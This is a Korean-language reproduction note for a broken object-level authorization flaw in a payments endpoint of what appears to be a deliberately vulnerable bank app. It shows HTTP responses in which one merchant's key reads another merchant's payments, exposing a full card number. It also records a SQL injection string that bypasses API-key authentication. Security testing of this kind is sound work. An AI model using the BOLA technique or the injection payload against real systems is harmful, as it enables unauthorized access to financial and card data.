# Commando-X/vuln-bank — GET /api/v1/payments/merchant_id/{id}

> 핸드오프에 원래 적혀 있던 `/transactions/{account_number}`, `/check_balance/{account_number}`는 인증 데코레이터가 전혀 없어 FAIL 처리하고, 이 경로로 교체했다.

## (1) 무인증

```
HTTP/1.0 401 UNAUTHORIZED
Content-Type: application/json

{
  "accepted_auth_methods": ["X-Merchant-Api-Key", "Authorization: Bearer ***"],
  "message": "Missing or invalid merchant credentials",
  "status": "error"
}
```

## (2) A의 키로 A 자신의 merchant_id (id=4)

`payments: []` — A는 결제 내역이 없어서 빈 배열.

## (3) A의 키로 B의 merchant_id (id=5) — BOLA 재현

```
HTTP/1.0 200 OK
Content-Type: application/json

{
  "debug_info": {
    "looked_up_by_merchant": {
      "api_key": "vk_cf2661b79280502b34a8b9d1e31a610b69e6f3ea292e08d0d6140d7ce7281efd",
      "auth_method": "api_key",
      "email": "mA@x.io",
      "id": 4,
      "name": "MerchantA"
    }
  },
  "merchant_id": 5,
  "payments": [
    {
      "amount": 49.99,
      "authorization_code": "AUTH1795243852716",
      "card_number": "4214504914564183",
      "created_at": "2026-11-21 06:50:52.666216",
      "merchant_id": 5,
      "merchant_name": "MerchantB",
      "merchant_order_id": "ORDER-B-1",
      "payment_status": "completed"
    }
  ],
  "status": "success"
}
```

`debug_info.looked_up_by_merchant`는 인증한 호출자(A, id=4)인데, 최상위 `merchant_id`는 조회 대상(B, id=5)이다 — 이 둘의 불일치가 BOLA 증거다. B의 카드번호 전체가 그대로 노출됐다.

별도 결함(선정 근거 아님, 기록용): `X-Merchant-Api-Key`에 `' OR '1'='1`을 넣으면 인증 자체가 SQL 인젝션으로 우회됐다.
